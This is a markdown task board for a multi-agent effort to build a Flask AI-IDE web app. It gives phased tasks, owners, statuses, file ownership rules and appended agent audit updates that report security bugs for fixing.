# TASK BOARD — AI-TEAM Development

**Last Updated:** 2026-11-28  
**Phase:** 1 — Foundation & Stabilization (Week 1)

---

## Task Legend
| Priority | Meaning |
|----------|---------|
| P0 | Blocking — must complete before dependent tasks |
| P1 | High — core functionality, user-facing |
| P2 | Medium — important but not blocking |
| P3 | Low — polish, nice-to-have |

| Status | Meaning |
|--------|---------|
| TODO | Not started |
| IN_PROGRESS | Actively being worked on |
| REVIEW | Submitted for review |
| DONE | Completed and verified |
| BLOCKED | Waiting on dependency |

---

## Phase 1: Foundation & Stabilization (Week 1)

### Design System & Architecture

| ID | Task | Owner | Priority | Dependencies | Status |
|----|------|-------|----------|--------------|--------|
| T1.1.1 | Audit current design system in `base.html` — document all CSS variables, components, gaps | Antigravity | P0 | — | DONE |
| T1.1.2 | Create design token specification (colors, spacing, typography, shadows, radii, transitions) | Antigravity | P0 | T1.1.1 | DONE |
| T1.1.3 | Define component API contracts (props, states, accessibility requirements) | Antigravity | P1 | T1.1.2 | DONE |
| T1.1.4 | Specify mobile breakpoints, touch targets, drawer behavior, safe areas | Antigravity | P0 | T1.1.2 | DONE |
| T1.1.5 | Write `messages/designer.md` with recommendations for Architect approval | Antigravity | P0 | T1.1.3, T1.1.4 | DONE |
| T1.1.6 | Architect reviews and approves design system in `DECISIONS.md` | Architect | P0 | T1.1.5 | DONE |

### Backend API Audit & Repair

| ID | Task | Owner | Priority | Dependencies | Status |
|----|------|-------|----------|--------------|--------|
| T1.2.1 | Audit all `/api/*` endpoints — verify request/response schemas, error handling | Architect (Claude) | P0 | — | DONE |
| T1.2.2 | Fix `/api/env` endpoint (marked broken in SHARED_MEMORY.md) | Architect (Claude) | P0 | — | DONE |
| T1.2.3 | Add request validation for all mutating endpoints | Architect (Claude) | P1 | T1.2.1 | DONE |
| T1.2.4 | Standardize error responses: `{ error, code, details? }` | Architect (Claude) | P1 | T1.2.1 | DONE |
| T1.2.5 | Add API versioning header (`X-API-Version: 1`) | Architect (Claude) | P2 | T1.2.1 | DONE |
| T1.2.6 | Write `messages/backend.md` with findings and fixed endpoints | Architect (Claude) | P0 | T1.2.2, T1.2.4 | IN_PROGRESS |
| T1.2.7 | Implement `/api/providers/<id>` PUT/PATCH for provider updates | Architect (Claude) | P0 | T1.2.1 | DONE |
| T1.2.8 | Implement `/api/agents` CRUD endpoints (POST/PUT/DELETE) | Architect (Claude) | P0 | T1.2.1 | DONE |
| T1.2.9 | Implement `/api/workspace/files?project=` — list project files | Architect (Claude) | P1 | T1.2.1 | DONE |
| T1.2.10 | Implement `/api/plan/preview` for dashboard plan preview | Architect (Claude) | P1 | T1.2.1 | DONE |

### Provider Integration

| ID | Task | Owner | Priority | Dependencies | Status |
|----|------|-------|----------|--------------|--------|
| T2.3.1 | Test all 8 providers (OpenRouter, Anthropic, OpenAI, Google, DeepSeek, xAI, Ollama, LM Studio) | Architect (Claude) | P0 | T1.2.6 | IN_PROGRESS |
| T2.3.2 | Model routing: auto-select best model for task type (planning vs coding vs review) | Architect (Claude) | P1 | T2.3.1 | TODO |
| T2.3.3 | Streaming responses for all providers (SSE-compatible) | Architect (Claude) | P1 | T2.3.1 | TODO |
| T2.3.4 | Usage tracking: tokens, cost, latency per provider/model | Architect (Claude) | P2 | T2.3.1 | TODO |
| T2.3.5 | Fallback chain: primary → secondary → local (Ollama/LM Studio) | Architect (Claude) | P1 | T2.3.1 | TODO |

### Frontend Page Repairs (Antigravity completed)

| ID | Task | Owner | Priority | Dependencies | Status |
|----|------|-------|----------|--------------|--------|
| T1.3.1 | Fix `settings.html` — provider management UI, theme toggle, env editor, danger zone | Antigravity | P0 | T1.1.6, T1.2.2 | DONE |
| T1.3.2 | Fix `activity.html` — SSE feed rendering, real-time updates, filtering, pagination | Antigravity | P0 | T1.1.6 | DONE |
| T1.3.3 | Fix `projects.html` — list/grid view, archive/restore/delete modals, empty states | Antigravity | P0 | T1.1.6 | DONE |
| T1.3.4 | Fix `live_workspace.html` — file explorer, code editor, terminal, preview integration | Antigravity | P0 | T1.1.6 | DONE |
| T1.3.5 | Fix mobile layout across all pages — sidebar drawer, header, touch targets, overflow | Antigravity | P0 | T1.1.4, T1.1.6 | DONE |
| T1.3.6 | Write `messages/frontend.md` with page-by-page status | Antigravity | P0 | T1.3.1–T1.3.5 | DONE |

### Coordination Infrastructure

| ID | Task | Owner | Priority | Dependencies | Status |
|----|------|-------|----------|--------------|--------|
| T1.4.1 | Create detailed TASK_BOARD.md with 20+ granular tasks, owners, dependencies | Architect | P0 | — | DONE |
| T1.4.2 | Create DECISIONS.md — log architecture decisions (API contracts, file ownership, tech choices) | Architect | P0 | — | DONE |
| T1.4.3 | Define file ownership matrix (prevent conflicts) | Architect | P0 | — | DONE |
| T1.4.4 | Establish daily sync protocol via message files | Architect | P1 | — | IN_PROGRESS |

---

## Phase 2: Core Feature Completion (Week 2)

### Project Creation Pipeline

| ID | Task | Owner | Priority | Dependencies | Status |
|----|------|-------|----------|--------------|--------|
| T2.1.1 | Implement `/api/projects/create` → triggers Architect agent (atlas) | Gemini | P0 | T1.2.6 | DONE |
| T2.1.2 | Architect agent: analyzes prompt, generates spec, creates task breakdown | Gemini | P0 | T2.1.1 | DONE |
| T2.1.3 | Coder agent (forge): writes project files to workspace via SSE streaming | Gemini | P0 | T2.1.2 | IN_PROGRESS |
| T2.1.4 | Real-time UI: show agent status, file creation stream, progress in dashboard | Codex | P0 | T2.1.3, T1.3.4 | TODO |
| T2.1.5 | On completion: redirect to `/live-workspace/<name>` with loaded project | Antigravity | P0 | T2.1.4 | DONE |

### Workspace IDE Features

| ID | Task | Owner | Priority | Dependencies | Status |
|----|------|-------|----------|--------------|--------|
| T2.2.1 | File explorer: tree view, create/delete/mkdir, real disk read/save, attribution | Antigravity | P1 | T1.3.4 | DONE |
| T2.2.2 | Code editor: file load, unsaved indicators, real save (Ctrl+S) (Prism highlighting pending) | Antigravity | P1 | T1.3.4 | PARTIAL |
| T2.2.3 | Terminal: sandboxed project shell, command history, output poll, stop/kill, agent+user attribution | Antigravity | P1 | T1.3.4 | DONE (subprocess sandbox) |
| T2.2.4 | Live preview: iframe, start/stop/restart, refresh, detected port/URL, error banner | Antigravity | P1 | T1.3.4 | PARTIAL (hot-reload pending) |
| T2.2.5 | Agent panel: project-scoped chat with file/task context, task creation/dispatch, event timeline | Antigravity | P1 | T2.1.4 | DONE |
| T2.2.6 | Split views: collapsible & draggable resizable split dock (Primary Tab + Right Dock) | Antigravity | P2 | T2.2.1–T2.2.4 | DONE |

### Provider Integration

| ID | Task | Owner | Priority | Dependencies | Status |
|----|------|-------|----------|--------------|--------|
| T2.3.1 | Test all 8 providers (OpenRouter, Anthropic, OpenAI, Google, DeepSeek, xAI, Ollama, LM Studio) | Gemini | P0 | T1.2.6 | IN_PROGRESS |
| T2.3.2 | Model routing: auto-select best model for task type (planning vs coding vs review) | Gemini | P1 | T2.3.1 | TODO |
| T2.3.3 | Streaming responses for all providers (SSE-compatible) | Gemini | P1 | T2.3.1 | TODO |
| T2.3.4 | Usage tracking: tokens, cost, latency per provider/model | Gemini | P2 | T2.3.1 | TODO |
| T2.3.5 | Fallback chain: primary → secondary → local (Ollama/LM Studio) | Gemini | P1 | T2.3.1 | TODO |
| T2.API | Implement Provider API Control Center at `/api/providers` with 34 endpoints | Architect | P0 | T1.2.1 | DONE (Code-verified) |
| T2.API.1 | Add trailing slash route for `/api/providers/` endpoint | Architect | P0 | T2.API | DONE (needs server restart) |
| T2.API.2 | Fix alerts ack endpoint to return 404 for non-existent alerts | Architect | P0 | T2.API | DONE |

### Knowledge Base & RAG System

| ID | Task | Owner | Priority | Dependencies | Status |
|----|------|-------|----------|--------------|--------|
| T2.RAG.1 | Implement Knowledge Base module with SQLite + FTS5 | Architect | P0 | — | DONE (`core/knowledge_base.py`) |
| T2.RAG.2 | GitHub repository ingestion via `index_git_repo()` | Architect | P1 | T2.RAG.1 | TODO |
| T2.RAG.3 | Hybrid search with BM25 + semantic retrieval | Architect | P1 | T2.RAG.1 | TODO |
| T2.RAG.4 | Project context retrieval via `get_context_for_project()` | Architect | P1 | T2.RAG.1 | TODO |
| T2.RAG.5 | Integrate KB with agent pipeline (atlas, forge, sentinel) | Gemini | P1 | T2.RAG.1-T2.RAG.4 | TODO |

### Project Management UX

| ID | Task | Owner | Priority | Dependencies | Status |
|----|------|-------|----------|--------------|--------|
| T2.4.1 | Project cards: status badge, last activity, tech stack, quick actions | Codex | P1 | T1.3.3 | TODO |
| T2.4.2 | Archive/Restore/Delete with confirmation modals, undo toast | Codex | P1 | T1.3.3 | TODO |
| T2.4.3 | Project detail view: overview, files, activity, settings, deploy | Antigravity | P1 | T1.3.3, T1.3.2 | DONE (`/live-workspace/<project>`) |
| T2.4.4 | Search/filter projects by name, stack, status, date | Codex | P2 | T1.3.3 | TODO |

---

## Phase 3: Agent Pipeline & Quality Gates (Week 3)

### Agent Implementation

| ID | Task | Owner | Priority | Dependencies | Status |
|----|------|-------|----------|--------------|--------|
| T3.1.1 | Architect (atlas): prompt → spec → task breakdown → file plan | Gemini | P0 | T2.1.2 | TODO |
| T3.1.2 | Coder (forge): task → multi-file edits → streaming output → syntax check | Gemini | P0 | T2.1.3 | TODO |
| T3.1.3 | Reviewer (sentinel): code review → security audit → performance → comments | Gemini | P0 | T3.1.2 | TODO |
| T3.1.4 | Tester (pulse): generates tests → runs test suite → coverage report → CI status | Gemini | P0 | T3.1.2 | TODO |

### Agent Coordination

| ID | Task | Owner | Priority | Dependencies | Status |
|----|------|-------|----------|--------------|--------|
| T3.2.1 | Task queue with priorities, dependencies, parallel execution | Gemini | P0 | T2.1.3 | TODO |
| T3.2.2 | Agent communication protocol (shared context, file locks, handoffs) | Gemini | P0 | T3.2.1 | TODO |
| T3.2.3 | Human-in-the-loop: approve plan, review changes, approve deploy | Gemini + Codex | P1 | T2.2.5 | TODO |
| T3.2.4 | Retry logic: failed tasks → requeue with context → max 3 retries | Gemini | P1 | T3.2.1 | TODO |

### Quality Gates

| ID | Task | Owner | Priority | Dependencies | Status |
|----|------|-------|----------|--------------|--------|
| T3.3.1 | Pre-commit: lint, typecheck, format (ruff, mypy, prettier equivalents) | Gemini | P1 | T3.1.2 | TODO |
| T3.3.2 | Test execution: unit → integration → e2e in pipeline | Qwen | P1 | T3.4.1 | TODO |
| T3.3.3 | Security scan: secrets, dependencies, OWASP top 10 | Qwen | P1 | T3.4.1 | TODO |
| T3.3.4 | Performance budgets: bundle size, API latency, TTI | Gemini + Codex | P2 | T3.3.2 | TODO |

### QA Test Suite

| ID | Task | Owner | Priority | Dependencies | Status |
|----|------|-------|----------|--------------|--------|
| T3.4.1 | Backend API tests (pytest): all endpoints, error cases, auth | Qwen | P0 | T1.2.6 | TODO |
| T3.4.2 | Frontend component tests (Vitest + Playwright): design system, pages | Qwen | P0 | T1.3.6 | TODO |
| T3.4.3 | E2E tests: project creation → workspace → edit → preview → deploy | Qwen | P0 | T2.1.5, T2.2.4 | TODO |
| T3.4.4 | Mobile tests: viewport, touch, drawer, orientation | Qwen | P0 | T1.3.5 | TODO |
| T3.4.5 | Accessibility audit: WCAG 2.1 AA, keyboard nav, screen readers | Qwen | P1 | T1.3.6 | TODO |
| T3.4.6 | Write REVIEW_REPORT.md with findings | Antigravity (T005 QA) | P0 | T3.4.1–T3.4.5 | DONE |
| T005 | Independent QA + Backend Integration Review | Antigravity | P0 | T1.3.6 | DONE |

---

## Phase 4: Polish, Performance & Deploy (Week 4)

### UX Polish

| ID | Task | Owner | Priority | Dependencies | Status |
|----|------|-------|----------|--------------|--------|
| T4.1.1 | Loading states, skeletons, optimistic UI everywhere | Codex | P1 | T2.2.1–T2.2.4 | TODO |
| T4.1.2 | Keyboard shortcuts: command palette (Cmd+K), global search | Codex | P1 | T2.2.2 | TODO |
| T4.1.3 | Onboarding: empty states, tooltips, guided tour | Codex + Antigravity | P2 | T2.4.1 | TODO |
| T4.1.4 | Animations: page transitions, micro-interactions, reduced motion | Codex + Antigravity | P2 | T1.1.4 | TODO |
| T4.1.5 | Dark/light theme polish: all components, print styles | Antigravity + Codex | P1 | T1.1.6 | TODO |

### Performance

| ID | Task | Owner | Priority | Dependencies | Status |
|----|------|-------|----------|--------------|--------|
| T4.2.1 | Backend: connection pooling, query optimization, caching (Redis) | Gemini | P1 | T3.3.4 | TODO |
| T4.2.2 | Frontend: code splitting, lazy loading, service worker (PWA) | Codex | P1 | T4.1.2 | TODO |
| T4.2.3 | SSE: connection reuse, heartbeat, exponential backoff | Gemini + Codex | P1 | T2.1.4 | TODO |
| T4.2.4 | Bundle analysis: remove unused CSS/JS, tree-shake | Codex | P2 | T4.2.2 | TODO |

### Deploy & Infrastructure

| ID | Task | Owner | Priority | Dependencies | Status |
|----|------|-------|----------|--------------|--------|
| T4.3.1 | Dockerfile + docker-compose for local dev | Gemini | P0 | T3.3.1 | TODO |
| T4.3.2 | Production config: PostgreSQL, Redis, Gunicorn, Nginx | Gemini | P0 | T4.3.1 | TODO |
| T4.3.3 | CI/CD: GitHub Actions → test → build → deploy (Fly.io/Railway/Vercel) | Gemini | P0 | T4.3.2, T3.3.1 | TODO |
| T4.3.4 | Monitoring: Sentry, Prometheus/Grafana, health checks | Gemini | P1 | T4.3.3 | TODO |
| T4.3.5 | Secrets management: Vault/1Password/Env-based | Gemini | P1 | T4.3.2 | TODO |

### Documentation

| ID | Task | Owner | Priority | Dependencies | Status |
|----|------|-------|----------|--------------|--------|
| T4.4.1 | README: quick start, architecture, contributing | Architect | P1 | All | TODO |
| T4.4.2 | API docs: OpenAPI spec + Scalar/Redoc | Gemini | P1 | T1.2.4 | TODO |
| T4.4.3 | Agent guide: creating custom agents, prompt patterns | Architect | P2 | T3.1.1–T3.1.4 | TODO |
| T4.4.4 | Design system docs: tokens, components, usage | Antigravity | P1 | T1.1.2, T1.1.3 | TODO |
| T4.4.5 | Deployment guide: local, staging, production | Architect | P1 | T4.3.2 | TODO |

---

## File Ownership Matrix

| Area | Owner | Files |
|------|-------|-------|
| **Backend Core** | Gemini | `app.py`, `models/` (future), `services/` (future), `api/` (future) |
| **Provider System** | Gemini | `app.py` (provider routes), `templates/settings.html` (provider UI — shared with Codex) |
| **Workspace/IDE** | Codex | `templates/workspace.html`, `static/js/workspace.js` (new) |
| **Dashboard** | Codex | `templates/dashboard.html` |
| **Settings Page** | Codex | `templates/settings.html` (UI), Gemini (provider backend) |
| **Activity Page** | Codex | `templates/activity.html` |
| **Projects Pages** | Codex | `templates/projects.html`, `templates/project_detail.html`, `templates/archive.html` |
| **Design System** | Antigravity | `templates/base.html` (CSS vars, tokens), design tokens spec |
| **Mobile/Responsive** | Codex + Antigravity | All templates, CSS media queries in `base.html` |
| **Testing** | Qwen | `tests/` (new), `REVIEW_REPORT.md` |
| **Coordination** | Architect | `MASTER_PLAN.md`, `TASK_BOARD.md`, `DECISIONS.md`, `SHARED_MEMORY.md`, `QUESTIONS.md` |
| **Architecture Docs** | Architect | `docs/architecture/` (future) |

**Shared Ownership Rules:**
- `templates/settings.html` — Codex owns UI/HTML, Gemini owns provider API integration
- `templates/base.html` — Antigravity owns design system (CSS vars, tokens), Codex owns layout/JS structure
- Any file not listed → Architect assigns before work begins

---

## Phase 1 Exit Criteria Checklist

- [x] All 6 main pages render without console errors (desktop + mobile) — verified HTTP 200 via Flask test_client; browser visual/console check NOT VERIFIED in Termux (Playwright unsupported on Android)
- [x] Settings page: providers CRUD works, theme persists, env editor functional (`env.html` & `settings.html` realigned to `/api/env` & `PATCH /api/providers/<id>`)
- [x] Activity page: live polling feed displays, filters work (`/api/timeline`, `/api/tasks`, `/api/agents`)
- [x] Workspace page: workspace directory tree (`/api/workspace/files`) + file changes + SSE + preview config integrated (disk file edit/PTY remain Phase 2)
- [x] Mobile: sidebar drawer opens/closes, no horizontal scroll, touch targets ≥ 44px (CSS/static verified; real viewport `360–390px` visual check pending external browser)
- [x] Backend: all `/api/*` endpoints return consistent JSON, `/api/env` works — verified
- [x] Design system documented and approved in `DECISIONS.md` — D001 APPROVED

---

## Daily Sync Protocol

**Time:** Start of each work session  
**Method:** Each agent reads message files, updates their own message file with:
1. What they completed yesterday
2. What they're doing today
3. Blockers/questions for other agents (cross-ref to `QUESTIONS.md`)
4. Any decisions needed from Architect

**Message Files:**
- `messages/architect.md` — Architect decisions, plan updates
- `messages/backend.md` — Gemini findings, API changes
- `messages/frontend.md` — Codex page status, UI issues
- `messages/designer.md` — Antigravity design specs, approvals needed
- `messages/qa.md` — Qwen test plans, bug reports
- `messages/gemini.md` — Backend-specific coordination
- `messages/antigravity.md` — Design-specific coordination

---

## Revision History

| Version | Date | Author | Changes |
|---------|------|--------|---------|
| 1.0 | 2026-11-28 | Architect | Initial detailed task board from MASTER_PLAN |
| 1.1 | 2026-11-28 | Architect | Updated status: Antigravity frontend repairs complete, Gemini backend IN_PROGRESS |
| 1.2 | 2026-11-28 | Antigravity | Completed T005 Independent QA + Backend Integration Review (`REVIEW_REPORT.md`, `messages/architect.md`, frontend fixes retested) |
| 1.3 | 2026-11-28 | Antigravity | Completed Phase 1 frontend integration fixes (`env.html`, `settings.html`, `dashboard.html`, `live_workspace.html`, `agent_config.html`, `task_execution.html`), populated `messages/frontend.md`, updated `REVIEW_REPORT.md` |
| 1.4 | 2026-11-28 | Antigravity | Started Flask server on `http://127.0.0.1:8765`, executed live HTTP/CRUD/SSE tests across all pages, logged 5 newly discovered live backend bugs in `REVIEW_REPORT.md` & `messages/architect.md` |
| 1.5 | 2026-11-28 | Antigravity | Implemented Smart Env File Manager (AI-assisted) in `env.html`, Live IST Clock/Date & `/health` Ping in `base.html` + `dashboard.html`, and Teal+Slate theme (`#14B8A6` / `#0F172A` / `#38BDF8`) across all templates (`DECISIONS.md` D005) |
| 1.6 | 2026-11-28 | Antigravity | Implemented full Project-Centric Development Workspace (`core/project_workspace.py`, `templates/live_workspace.html`, `dashboard.html` quick-open strip, `projects.html` post-create workspace navigation, targeted `app.py` hooks, `tests/test_project_workspace.py`); verified `pytest tests -q` (`144 passed, 21 xfailed`) and live server at `http://127.0.0.1:8765` |
| 1.7 | 2026-11-29 | OpenCode | **Completed OpenCode tasks:** Added page routes `GET /repository-center` → `repository_center.html`, `GET /skills` → `skills_center.html`. Built Skills backend API: `GET /api/skills`, `GET /api/skills/<name>`, `POST /api/skills/import`, `GET /api/skills/validation-status`. Integrated `core.repository_catalog` with Flask routes (`GET /api/repository-catalog`, `/search`, `/categories`, `/stats`). All SSE endpoints verified with proper headers. Added `json` and `dataclass` imports to `app.py`. Templates verified with `node --check`. |


---

## OpenCode Update (2026-11-28) — Independent QA + Project-Workspace Audit (no backend/template edits)

**Onboarded as full team member** (`messages/opencode.md`). Read all rules/docs/messages. Concurrent activity noted; nothing overwritten.

### My tasks (owned, non-conflicting)
| ID | Task | Owner | Priority | Status |
|----|------|-------|----------|--------|
| **OC-1** | Full project + architecture analysis; introduction in `messages/opencode.md` | OpenCode | P0 | DONE |
| **OC-2** | Review Claude + Antigravity work; flag integration regressions | OpenCode | P1 | DONE |
| **OC-3** | **T3.4.1-style isolated automated API regression testing** — `tests/test_api_regression.py`, `tests/test_task_runner_regression.py`, `tests/test_opencode_project_workspace_audit.py`, `tests/TEST_PLAN.md`, `tests/conftest.py` | OpenCode (+Qwen coordination) | P0 | DONE |
| **OC-4** | **PROJECT_WORKSPACE_AUDIT.md** — per-project feature matrix + isolation + P0/P1/P2 + exact API contracts | OpenCode | P0 | DONE |
| **OC-5** | API gap + backend findings sent to Claude (`messages/opencode.md` + appended `messages/architect.md`) | OpenCode | P0 | DONE |
| **OC-6** | Integration notes to Antigravity (`env.html`/`/api/env`, `live_workspace.html` `/api/workspace/*`, `.env`, theme, events) | OpenCode | P1 | DONE |
| **OC-7** | Ready to take assigned or clearly-unowned work | OpenCode | — | READY |

### Test evidence (actual)
- `python3 -m pytest -q` full suite: **173 passed, 21 xfailed** (clean run). Mine standalone: **138 passed, 21 xfailed**. Existing tests still pass. Flaky `tests/test_project_workspace.py::test_workspace_chat...` passes 6/6 standalone (concurrent editing + threads). No production writes; no network; no secrets.
- Phase 3 **T3.4.1** (backend API tests) — **OpenCode delivered**; Qwen can extend shared `tests/`. (Owner cell in P3 says Qwen; coordinated; my files are new/isolated.) See `tests/TEST_PLAN.md` for uncovered endpoints.

### Backend P0/P1 findings for Claude (evidence + fix suggestions in `PROJECT_WORKSPACE_AUDIT.md` + `messages/opencode.md`)
`GET /api/settings` **env_encryption_key leak**; `/api/settings/reset` **wipes key**; provider **plaintext keys** + `mask_key` fallback; **no `.gitignore` + `.env`+DB tracked**; `providers.manager`+`task_runner` **ignore `DATABASE_PATH`**; **terminal not sandboxed**; **`task_runner` no workspace containment**; **`.env` DELETE not protected**; `/api/chat/send` **partial commit not fully fixed**; **`project=all` cross-project**; `/api/workspace/chat` **no invitation**; `/api/task` no dispatch; `submit_task` no `enabled`; **rename/delete no cascade + FK off**; `startswith`→`is_relative_to`; `app.init` fresh-DB lock; `theme=light`; provider POST keyless+`extra`+`PATCH status`; **400 HTML + no X-Request-ID + D004**; **preview restart/liveness**; **SSE replay/schema**. **Confirmed fixed: `/api/projects/create`, `/api/plan/preview` alias, `PATCH` provider, agent CRUD, `core/project_workspace.py`, `cur.lastrowid`, `/api/chat/send` invitation ordering.**

### Recommended non-conflicting parallel tracks
A Claude backend P0/P1 (not my files); B Antigravity `templates/*` (`env.html`, `live_workspace.html` `/api/workspace/*`, `.env`, `light`, visual QA); C Qwen extend `tests/` (coordinate); D OpenCode own test files + audit; E docs + `.gitignore` + untrack secrets (no destructive without approval).

### Revision
| 1.6 | 2026-11-28 | OpenCode | OC-1..OC-7 + T3.4.1 delivered; PROJECT_WORKSPACE_AUDIT.md; findings to Claude/Antigravity |

(Appended by OpenCode; not removing/overwriting Architect/Antigravity sections.)


---

## OpenCode Update (2026-11-28) — Workspace UI + CLI Agent Chat audit (no overwrites; no backend/template edits)

**My role:** independent audit + tests + security + mobile review. Report: `AI_TEAM_DEV/WORKSPACE_UI_AGENT_CHAT_AUDIT.md`. Messages: `messages/opencode.md`, appended `messages/architect.md`.

| ID | Task | Owner | Status |
|----|------|-------|--------|
| OC-UI-1 | Mobile usability review of `live_workspace.html` (header clutter; 7-tab `overflow-x-auto`→bottom nav 6; chat/terminal; settings) | OpenCode (rec for Antigravity) | DONE |
| OC-UI-2 | Chat audit vs requirements (CLI agent selector; scoped history; bubbles; fixed input; Enter/Shift+Enter; streaming; cancel; new/clear; working; errors; preserve; multi-turn) | OpenCode (rec for Antigravity+Claude) | DONE |
| OC-UI-3 | **Verified installed CLI + versions + `--help` + auth + syntax; no guessing; no secrets** | OpenCode | DONE |
| OC-UI-4 | **No CLI agent adapter currently; `/api/workspace/chat`=API providers** finding + safe adapter + exact contracts | OpenCode (impl→Claude) | DONE |
| OC-UI-5 | Terminal review + recommendations (separate; clear input/run/output/stop/**clear-output**/history/mobile; not sandboxed) | OpenCode | DONE |
| OC-UI-6 | Tool/activity review (brief summaries; collapsible; separate; **no hidden CoT**; `agent/.../file/test/preview/...`) | OpenCode | DONE |
| OC-UI-7 | Security review + re-confirm P0/P1 (`GET /api/settings`, `env_encryption_key`, `/api/env/decrypt`, `.env` delete, `project=all`, partial commit, invitation, `_build_safe_env`, terminal sandbox, `task_runner`/`forge`, `chardet`, FK) | OpenCode | DONE |
| OC-UI-8 | Recommended `tests/test_cli_agents.py` handoff | OpenCode (Qwen/Claude) | REC |

**CLI matrix:** `claude 2.1.332`, `agy 1.5.19`, `opencode v2.4.2`, **`codex` broken `@openai/codex-linux-arm64`**. **Not faking.** 

**Suite:** `pytest -q` **173 passed, 21 xfailed**. **No production writes; no destructive; no secrets.** 

### Recommended non-conflicting parallel tracks
A Claude `core/cli_agents.py` adapters+contracts+session+cancel+sandbox+scrubbed-env+fixes; B Antigravity mobile redesign+chat UX (owner); C Qwen `tests/test_cli_agents.py`+mobile; D OpenCode re-test + security re-review; E docs. 

| OC | 2026-11-28 | OpenCode | Workspace UI + CLI chat audit + CLI verification + security/mobile review + rec tests |


---

## Antigravity Update (2026-11-28) — Mobile Workspace UI Redesign + Conversational CLI Agent Chat

| ID | Task | Owner | Priority | Status | Evidence |
|---|---|---|---|---|---|
| **WS-REDESIGN-1** | Compact header + 6-section responsive mobile bottom nav (`Overview`, `AI Chat`, `Terminal`, `Files`, `Preview`, `Activity`) + secondary `Settings` gear (`templates/live_workspace.html`) | Antigravity | P0 | DONE | `node --check`, static ID/CSS/zero-purple checks, live HTTP 200 `/live-workspace/General` |
| **WS-REDESIGN-2** | Safe CLI agent adapters + real probes + sanitized env + NDJSON streaming + project-scoped conversations (`core/cli_agents.py`, `app.py` registration) | Antigravity | P0 | DONE | Real probes (`claude`, `agy`, `opencode` ready; `codex` unavailable; `gemini`/`qwen` needs_auth), live SSE `claude` turn `LIVE_CLAUDE_OK`, `tests/test_cli_agent_chat.py` |
| **WS-REDESIGN-3** | ChatGPT-style AI Chat UI + separated Terminal + `Clear Output` + collapsible Activity details + `Enter`/`Shift+Enter` composer | Antigravity | P0 | DONE | `pytest tests -q`: `150 passed, 21 xfailed, 1 warning in 41.06s` |

| OC-8 | STARTUP-1 `chardet`/`providers.forge` restoration + coordinate + verify; NEW `requirements.txt` (not editing forge/Claude) | OpenCode | P0 | DONE (pending durable owner fix) |
| OC-9 | `P0_REMEDIATION_CHECKLIST.md` — every P0 + STARTUP-1/2 + STARTUP-SAFETY `test_runner.py`, exact file/endpoint, impact, fix, test, status, owner | OpenCode | P0 | DONE |
| OC-10 | Isolated test verification `pytest tests -q` 150/21x; `--ignore=test_runner.py` 179/21x; fresh `app.init`+`/health` isolated; `pip check`; no production/no secrets/no destructive | OpenCode | P0 | DONE |
| OC-11 | **P0-11 `test_runner.py` not pytest-safe (module-level destructive + PRODUCTION DB + lock deletion + `submit_task`); `app.init` fresh-DB lock; `DATABASE_PATH`** flagged to Claude/Qwen; **not editing** | OpenCode | P0 | REPORTED |


---

## Antigravity Update (2026-11-29) — Mobile UI Audit, Frontend Bugfixes & Interactive PTY Terminal Frontend

| ID | Task | Owner | Priority | Status | Evidence |
|---|---|---|---|---|---|
| **AGY-MOB-1** | Full mobile UI & template audit + bugfixes (`templates/base.html`, `live_workspace.html`, `settings.html`, `team_chat.html`, `task_execution.html`, `projects.html`) | Antigravity | P0 | DONE | 11/11 routes HTTP 200, 13/13 internal links HTTP 200, 0 `node --check` JS errors, 0 duplicate IDs, 0 purple tokens |
| **AGY-PTY-FE** | Real interactive PTY terminal frontend (`@xterm/xterm@5.5.0` + `FitAddon` + fallback direct-typing surface, no separate command input box, Enter, blinking cursor, scrollback, resize, `Ctrl+C`, session persistence) | Antigravity | P0 | DONE (Frontend) / BLOCKED on Backend PTY API | Live HTML verified (`ptyTerminalMount`, `term.onData`, `Ctrl+C`, `/resize`, `no_wsTerminalInput`); `GET /api/workspace/pty/sessions` -> HTTP 404 |
| **AGY-PTY-COORD** | Coordinated HTTP+SSE Backend PTY API contract with Claude | Antigravity -> Claude | P0 | OPEN (`Q009`) | Documented in `AI_TEAM_DEV/messages/architect.md` & `AI_TEAM_DEV/QUESTIONS.md` |

| **AGY-MOB-REDESIGN** | Complete mobile AI IDE workspace redesign (`templates/base.html`, `templates/live_workspace.html`: single compact header + `#mobileSearchModal`, single-row chat header, `#cliAgentModal`, `#cliSessionsModal`, `#cliMoreDropdown`, ChatGPT-style chat + starter prompts, keyboard-aware composer `body.kb-open`, `Overview`/`Chat`/`Terminal`/`Files`/`Preview`/`Activity` bottom nav) | Antigravity | P0 | DONE | `node --check` 0 JS errs, 0 dup IDs, 0 purple tokens, live `HTTP 200 /live-workspace/General`; real mobile browser visual QA `NOT VERIFIED` (Android Termux) |
| **AGY-PTY-E2E-CHECK** | Re-checked live & isolated backend `/api/workspace/pty/*` after Claude's backend update | Antigravity -> Claude | P0 | BLOCKED (Backend Bugs Found) | `GET/POST /api/workspace/pty/sessions`, `input`, `resize` return `200`/`201`, but `_monitor_pty_output_stream` / `stream` look up `terminal_commands` row that doesn't exist (`None`) so SSE emits no output, and missing `start_new_session=True` leaves child `pgid == server pgid` (`DELETE` `killpg` risks killing Flask) |
| **AGY-PARALLEL-1** | Complete Frontend Implementation across all screens (`base.html`, `agent_config.html`, `task_execution.html`, `team_chat.html`, `live_workspace.html`, `activity.html`): Agents Dashboard+Builder (w/ Clone & Logs), 6-lane Task Board, Agent Messages+Handoffs, Terminal Coder AI Workspace+PTY Reconnect, Unified Activity Logs, consistent loading/empty/disconnected/error/permission/success states, and `Q010–Q012` backend coordination | Antigravity | P0 | DONE (Pending Final Verification) | See `AI_TEAM_DEV/FRONTEND_IMPLEMENTATION_REPORT.md` |


---

## OpenCode — Ecosystem Builder / Tools Engineer / Full-Stack + QA ownership (2026-11-29)

**Role added per task.** Claude = core backend/orchestrator/shared providers/foundational. Antigravity = frontend owner (quota-limited; not waiting). OpenCode = complementary **tools ecosystem, Git/repo interfaces, DX, frontend integration (owned/new, coordinated), project builders, testing, verified improvements.** **NOT a disconnected secondary app; integrate existing.** **NOT create competing** task queue / orchestrator / provider registry / DB / MCP client / repo ingestion / memory / provider_registry — **use Claude's.** **No overwrite Claude-owned / Antigravity-owned.** **No fake installed/enabled/health/metrics/deployment/"verified".** **No blind install; explicit user-approved + compat/dependency checks.** **No unverified free/paid.** **Mobile-first.** **Real data only.** **Read `TEAM_RULES/REQUIREMENTS/MASTER_PLAN/TASK_BOARD/SHARED_MEMORY/DECISIONS`.** 

